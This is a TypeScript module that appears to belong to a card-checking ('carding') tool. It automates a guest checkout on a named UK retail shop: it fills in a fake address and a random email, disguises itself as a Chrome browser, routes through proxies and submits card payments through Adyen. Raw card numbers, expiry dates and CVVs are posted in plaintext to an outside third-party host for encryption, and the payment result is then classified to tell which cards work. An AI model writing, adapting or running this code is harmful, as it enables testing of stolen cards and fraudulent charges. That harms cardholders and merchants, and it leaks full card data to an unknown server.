import { Impit } from "impit";
import type { GateModule, GateResult } from "@/models/gate";
import { classifyPayment, responses } from "@/gates/adyen/responses";

const origin = "https://www.royalcollectionshop.co.uk";
const productUrl = `${origin}/the-edwardians-age-of-elegance.html`;
const productId = "8199";
const userAgent =
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36";
const defaultLoadingContext = "https://checkoutshopper-live.adyen.com/checkoutshopper/";
const encryptUrl = "https://asianprozyy.us/encrypt/adyen";
const fallbackCarrier = "shqcustom1";
const fallbackMethod = "Royal_Mail_Tracked_48";

const firstNames = ["James", "Oliver", "Harry", "George", "Thomas", "Daniel"];
const lastNames = ["Smith", "Taylor", "Brown", "Wilson", "Evans", "Walker"];
const emailDomains = ["gmail.com", "outlook.com", "yahoo.com"];

type Json = Record<string, unknown>;
type CookieJar = Map<string, string>;

function asRecord(value: unknown): Json {
  return value && typeof value === "object" && !Array.isArray(value) ? (value as Json) : {};
}

function asString(value: unknown): string {
  return typeof value === "string" ? value : "";
}

function pick<T>(list: readonly T[]): T {
  return list[Math.floor(Math.random() * list.length)] as T;
}

function digits(length: number): string {
  let out = "";
  for (let index = 0; index < length; index += 1) {
    out += String(Math.floor(Math.random() * 10));
  }
  return out;
}

function hex(length: number): string {
  let out = "";
  for (let index = 0; index < length; index += 1) {
    out += "0123456789ABCDEF"[Math.floor(Math.random() * 16)];
  }
  return out;
}

function uuid(): string {
  return "xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx".replace(/[xy]/g, (char) => {
    const rand = Math.floor(Math.random() * 16);
    const value = char === "x" ? rand : (rand & 3) | 8;
    return value.toString(16);
  });
}

function detectBrand(pan: string): string {
  if (/^4/.test(pan)) return "visa";
  if (/^(5[1-5]|2[2-7])/.test(pan)) return "mc";
  if (/^3[47]/.test(pan)) return "amex";
  if (/^6(011|5|4[4-9])/.test(pan)) return "discover";
  if (/^(5018|5020|5038|6304|6759|676[1-3])/.test(pan)) return "maestro";
  if (/^3(0[0-5]|[68])/.test(pan)) return "diners";
  return "visa";
}

function ccTypeOf(brand: string): string {
  if (brand === "visa") return "VI";
  if (brand === "mc") return "MC";
  if (brand === "amex") return "AE";
  if (brand === "discover") return "DI";
  if (brand === "maestro") return "ME";
  if (brand === "diners") return "DN";
  return "VI";
}

function formatYear4(year: number): string {
  const value = String(year).trim();
  return value.length === 2 ? `20${value}` : value;
}

function randomEmail(): string {
  return `user${digits(10)}@${pick(emailDomains)}`;
}

function browserInfo(): Record<string, unknown> {
  return {
    acceptHeader: "*/*",
    colorDepth: 24,
    language: "en-US",
    javaEnabled: false,
    screenHeight: 864,
    screenWidth: 1536,
    userAgent,
    timeZoneOffset: -330,
  };
}

function buildAddress(): Record<string, unknown> {
  return {
    countryId: "GB",
    region: "JI",
    street: ["10 Downing Street", "Westminster"],
    company: "",
    telephone: digits(10),
    fax: "",
    postcode: "SW1A 2AA",
    city: "London",
    firstname: pick(firstNames),
    lastname: pick(lastNames),
  };
}

function documentHeaders(extra: Record<string, string> = {}): Record<string, string> {
  return {
    accept: "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
    "accept-language": "en-US,en;q=0.9",
    "cache-control": "no-cache",
    pragma: "no-cache",
    "sec-ch-ua": '"Google Chrome";v="159", "Not/A)Brand";v="8", "Chromium";v="159"',
    "sec-ch-ua-mobile": "?0",
    "sec-ch-ua-platform": '"Windows"',
    "sec-fetch-dest": "document",
    "sec-fetch-mode": "navigate",
    "sec-fetch-site": "same-origin",
    "sec-fetch-user": "?1",
    "upgrade-insecure-requests": "1",
    "user-agent": userAgent,
    ...extra,
  };
}

function ajaxHeaders(extra: Record<string, string> = {}): Record<string, string> {
  return {
    accept: "*/*",
    "accept-language": "en-US,en;q=0.9",
    "cache-control": "no-cache",
    pragma: "no-cache",
    "sec-ch-ua": '"Google Chrome";v="159", "Not/A)Brand";v="8", "Chromium";v="159"',
    "sec-ch-ua-mobile": "?0",
    "sec-ch-ua-platform": '"Windows"',
    "sec-fetch-dest": "empty",
    "sec-fetch-mode": "cors",
    "sec-fetch-site": "same-origin",
    "user-agent": userAgent,
    "x-requested-with": "XMLHttpRequest",
    ...extra,
  };
}

function apiHeaders(extra: Record<string, string> = {}): Record<string, string> {
  return {
    accept: "*/*",
    "accept-language": "en-US,en;q=0.9",
    "cache-control": "no-cache",
    "content-type": "application/json",
    pragma: "no-cache",
    origin,
    referer: `${origin}/checkout/`,
    "sec-ch-ua": '"Google Chrome";v="159", "Not/A)Brand";v="8", "Chromium";v="159"',
    "sec-ch-ua-mobile": "?0",
    "sec-ch-ua-platform": '"Windows"',
    "sec-fetch-dest": "empty",
    "sec-fetch-mode": "cors",
    "sec-fetch-site": "same-origin",
    "user-agent": userAgent,
    "x-requested-with": "XMLHttpRequest",
    ...extra,
  };
}

type SessionResponse = {
  readonly status: number;
  readonly body: string;
  readonly url: string;
};

function mergeCookies(jar: CookieJar, headers: Headers): void {
  const raw = headers.getSetCookie ? headers.getSetCookie() : [];
  const values =
    raw.length > 0 ? raw : headers.get("set-cookie") ? [headers.get("set-cookie") as string] : [];
  for (const value of values) {
    const pair = value.split(";")[0]?.trim() ?? "";
    const eq = pair.indexOf("=");
    if (eq <= 0) continue;
    const name = pair.slice(0, eq);
    const cookieValue = pair.slice(eq + 1);
    if (!cookieValue || cookieValue === "deleted") {
      jar.delete(name);
      continue;
    }
    jar.set(name, cookieValue);
  }
}

function cookieHeader(jar: CookieJar): string {
  return [...jar.entries()].map(([key, value]) => `${key}=${value}`).join("; ");
}

function createSession(proxyUrl: string | undefined) {
  const client = new Impit({
    browser: "chrome151",
    timeout: 30000,
    ignoreTlsErrors: true,
    proxyUrl,
  });
  const jar: CookieJar = new Map();

  const request = async (
    url: string,
    init: RequestInit = {},
    follow = false,
  ): Promise<SessionResponse> => {
    let currentUrl = url;
    let currentInit: RequestInit = { ...init };
    for (let hop = 0; hop < 6; hop += 1) {
      const headers = new Headers(currentInit.headers);
      const cookie = cookieHeader(jar);
      if (cookie) headers.set("cookie", cookie);
      const response = await client.fetch(currentUrl, {
        method: (currentInit.method ?? "GET") as "GET" | "POST",
        headers,
        body: currentInit.body as string | undefined,
        redirect: "manual",
      });
      mergeCookies(jar, response.headers);
      const body = await response.text();
      const location = response.headers.get("location");
      const isRedirect = response.status >= 300 && response.status < 400 && Boolean(location);
      const method = (currentInit.method ?? "GET").toUpperCase();
      if (!follow || !isRedirect || method === "POST") {
        return { status: response.status, body, url: currentUrl };
      }
      currentUrl = new URL(location as string, currentUrl).toString();
      currentInit = { ...currentInit, method: "GET", body: undefined };
    }
    throw new Error("Too many redirects");
  };

  return { jar, request };
}

type ProxiedFetch = (
  fetchImpl: typeof fetch,
  url: string,
  init?: RequestInit,
) => Promise<Response>;

function proxied(proxyUrl: string | undefined): ProxiedFetch {
  return (fetchImpl, url, init = {}) => {
    if (!proxyUrl) {
      return fetchImpl(url, init);
    }
    return fetchImpl(url, { ...init, proxy: proxyUrl } as RequestInit & { proxy: string });
  };
}

function extractFormKey(html: string): string {
  const json = /"form_key"\s*:\s*"([^"]+)"/.exec(html)?.[1];
  if (json) return json;
  const input = /name=["']form_key["'][^>]*value=["']([^"']+)["']/i.exec(html)?.[1];
  if (input) return input;
  return /value=["']([^"']+)["'][^>]*name=["']form_key["']/i.exec(html)?.[1] ?? "";
}

function extractLoadingContext(html: string): string {
  const match = /(https:\/\/checkoutshopper[^"'\s]+\/checkoutshopper\/)/.exec(html)?.[1];
  return match ?? defaultLoadingContext;
}

async function fetchPublicKey(
  request: ProxiedFetch,
  fetchImpl: typeof fetch,
  loadingContext: string,
  clientKey: string,
): Promise<string> {
  const response = await request(fetchImpl, `${loadingContext}v1/clientKeys/${clientKey}`, {
    headers: {
      "user-agent": userAgent,
      accept: "application/json, text/plain, */*",
      origin,
    },
    signal: AbortSignal.timeout(15000),
  });
  const data = asRecord(await response.json().catch(() => ({})));
  return asString(data.publicKey);
}

type EncryptedCard = {
  readonly encryptedCardNumber: string;
  readonly encryptedExpiryMonth: string;
  readonly encryptedExpiryYear: string;
  readonly encryptedSecurityCode: string;
  readonly riskData?: string;
};

async function encryptCard(
  request: ProxiedFetch,
  fetchImpl: typeof fetch,
  publicKey: string,
  card: { readonly number: string; readonly cvv: string; readonly month: number; readonly year: number },
): Promise<EncryptedCard> {
  const pan = card.number.replace(/\s/g, "");
  const month = String(Math.trunc(card.month));
  const year4 = formatYear4(card.year);
  const cvc = card.cvv.trim();
  const response = await request(fetchImpl, encryptUrl, {
    method: "POST",
    headers: { "content-type": "application/json", "user-agent": userAgent, accept: "*/*" },
    body: JSON.stringify({
      card: `${pan}|${month}|${year4}|${cvc}`,
      adyenKey: publicKey,
      version: "18",
    }),
    signal: AbortSignal.timeout(30000),
  });
  const enc = asRecord(await response.json().catch(() => ({})));
  if (
    response.status !== 200 ||
    !enc.success ||
    typeof enc.encryptedCardNumber !== "string" ||
    typeof enc.encryptedExpiryMonth !== "string" ||
    typeof enc.encryptedExpiryYear !== "string" ||
    typeof enc.encryptedSecurityCode !== "string"
  ) {
    throw new Error(`Card encryption failed: ${String(enc.message ?? "unknown error")}`);
  }
  return {
    encryptedCardNumber: enc.encryptedCardNumber,
    encryptedExpiryMonth: enc.encryptedExpiryMonth,
    encryptedExpiryYear: enc.encryptedExpiryYear,
    encryptedSecurityCode: enc.encryptedSecurityCode,
    riskData: typeof enc.riskData === "string" ? enc.riskData : undefined,
  };
}

type ShippingChoice = { readonly carrier: string; readonly method: string };

async function pickShippingMethod(
  request: (
    url: string,
    init: RequestInit,
  ) => Promise<SessionResponse>,
  restBase: string,
  cartId: string,
  address: Record<string, unknown>,
): Promise<ShippingChoice> {
  try {
    const response = await request(`${restBase}/guest-carts/${cartId}/estimate-shipping-methods`, {
      method: "POST",
      headers: apiHeaders(),
      body: JSON.stringify({ address }),
    });
    if (response.status === 200) {
      const parsed = JSON.parse(response.body) as unknown;
      if (Array.isArray(parsed)) {
        for (const entry of parsed) {
          const record = asRecord(entry);
          const carrier = asString(record.carrier_code);
          const method = asString(record.method_code);
          if (carrier && method && record.available !== false) {
            return { carrier, method };
          }
        }
      }
    }
  } catch {
    void 0;
  }
  return { carrier: fallbackCarrier, method: fallbackMethod };
}

function parseJsonRecord(body: string): Json {
  try {
    return asRecord(JSON.parse(body));
  } catch {
    return {};
  }
}

export const gate: GateModule = {
  command: "ady",
  category: "charge",
  async check({ card, parsedProxy, fetch: nativeFetch }) {
    const proxyUrl = parsedProxy?.url;
    const session = createSession(proxyUrl);
    const request = proxied(proxyUrl);

    try {
      const productPage = await session.request(productUrl, {
        headers: documentHeaders({ "sec-fetch-site": "none" }),
      });
      if (productPage.status >= 400) {
        return responses.error(`Product page unavailable (${productPage.status})`);
      }
      const formKey = extractFormKey(productPage.body);
      if (!formKey) {
        return responses.error("Form key missing");
      }
      session.jar.set("form_key", formKey);

      await session.request(
        `${origin}/customer/section/load/?sections=cart&update_section_id=true`,
        {
          headers: ajaxHeaders({ accept: "application/json", referer: productUrl }),
        },
      );

      const uenc = Buffer.from(productUrl, "utf8").toString("base64");
      const addBody = new URLSearchParams({
        uenc,
        product: productId,
        selected_configurable_option: "",
        related_product: "",
        item: productId,
        form_key: formKey,
        qty: "1",
        id: productId,
      }).toString();
      const addResponse = await session.request(`${origin}/ajaxcart/`, {
        method: "POST",
        headers: ajaxHeaders({
          "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
          origin,
          referer: productUrl,
        }),
        body: addBody,
      });
      if (addResponse.status >= 400) {
        return responses.error(`Add to cart failed (${addResponse.status})`);
      }

      const checkoutPage = await session.request(
        `${origin}/checkout/`,
        { headers: documentHeaders({ referer: `${origin}/checkout/cart/` }) },
        true,
      );
      if (checkoutPage.status === 429 || checkoutPage.status === 403) {
        return responses.error(`Checkout blocked (${checkoutPage.status})`);
      }
      if (checkoutPage.status !== 200) {
        return responses.error(`Checkout unavailable (${checkoutPage.status})`);
      }
      const cartId = /"quoteId"\s*:\s*"([^"]+)"/.exec(checkoutPage.body)?.[1] ?? "";
      let clientKey = /"clientKey"\s*:\s*"([^"]+)"/.exec(checkoutPage.body)?.[1] ?? "";
      const loadingContext = extractLoadingContext(checkoutPage.body);
      if (!cartId) {
        return responses.error("Cart id missing");
      }

      const restBase = `${origin}/rest/default/V1`;
      const address = buildAddress();

      const shipping = await pickShippingMethod(
        (url, init) => session.request(url, init),
        restBase,
        cartId,
        address,
      );
      const shippingResponse = await session.request(
        `${restBase}/guest-carts/${cartId}/shipping-information`,
        {
          method: "POST",
          headers: apiHeaders(),
          body: JSON.stringify({
            addressInformation: {
              shipping_address: address,
              billing_address: { ...address, saveInAddressBook: null },
              shipping_method_code: shipping.method,
              shipping_carrier_code: shipping.carrier,
              extension_attributes: {},
            },
          }),
        },
      );
      if (shippingResponse.status >= 400) {
        return responses.error(
          asString(parseJsonRecord(shippingResponse.body).message) ||
            `Shipping information failed (${shippingResponse.status})`,
        );
      }

      const adyenMethods = await session.request(
        `${restBase}/internal/guest-carts/${cartId}/retrieve-adyen-payment-methods`,
        {
          method: "POST",
          headers: apiHeaders(),
          body: JSON.stringify({ cartId, shippingAddress: address, form_key: formKey }),
        },
      );
      if (!clientKey) {
        clientKey =
          /clientKey["']?\s*[:=]\s*["']([A-Za-z0-9]{16,})["']/.exec(adyenMethods.body)?.[1] ?? "";
      }
      if (!clientKey) {
        return responses.error("Client key missing");
      }

      const email = randomEmail();
      const setPayment = await session.request(
        `${restBase}/guest-carts/${cartId}/set-payment-information`,
        {
          method: "POST",
          headers: apiHeaders(),
          body: JSON.stringify({
            cartId,
            paymentMethod: { method: "adyen_cc" },
            email,
          }),
        },
      );
      if (setPayment.status >= 400) {
        return responses.error(
          asString(parseJsonRecord(setPayment.body).message) ||
            `Set payment information failed (${setPayment.status})`,
        );
      }

      const publicKey = await fetchPublicKey(request, nativeFetch, loadingContext, clientKey);
      if (!publicKey) {
        return responses.error("Public key missing");
      }

      let enc: EncryptedCard;
      try {
        enc = await encryptCard(request, nativeFetch, publicKey, card);
      } catch (error) {
        return responses.error(error instanceof Error ? error.message : "Card encryption failed");
      }

      const pan = card.number.replace(/\s/g, "");
      const brand = detectBrand(pan);
      const stateData: Json = {
        paymentMethod: {
          type: "scheme",
          holderName: "",
          encryptedCardNumber: enc.encryptedCardNumber,
          encryptedExpiryMonth: enc.encryptedExpiryMonth,
          encryptedExpiryYear: enc.encryptedExpiryYear,
          encryptedSecurityCode: enc.encryptedSecurityCode,
          brand,
          checkoutAttemptId: `${uuid()}${Date.now()}${hex(32)}`,
        },
        browserInfo: browserInfo(),
        origin,
        clientStateDataIndicator: true,
      };
      if (enc.riskData) {
        stateData.riskData = { clientData: enc.riskData };
      }

      const payResponse = await session.request(
        `${restBase}/guest-carts/${cartId}/payment-information`,
        {
          method: "POST",
          headers: apiHeaders(),
          body: JSON.stringify({
            cartId,
            billingAddress: { ...address, saveInAddressBook: null },
            paymentMethod: {
              method: "adyen_cc",
              additional_data: {
                stateData: JSON.stringify(stateData),
                guestEmail: email,
                cc_type: ccTypeOf(brand),
                combo_card_type: "credit",
                is_active_payment_token_enabler: false,
                number_of_installments: "",
              },
              extension_attributes: { agreement_ids: [] },
            },
            email,
          }),
        },
      );

      const result: GateResult = classifyPayment(payResponse.status, payResponse.body);
      return result;
    } catch (error) {
      const message = error instanceof Error ? error.message : "Gate request failed";
      return responses.error(message);
    }
  },
};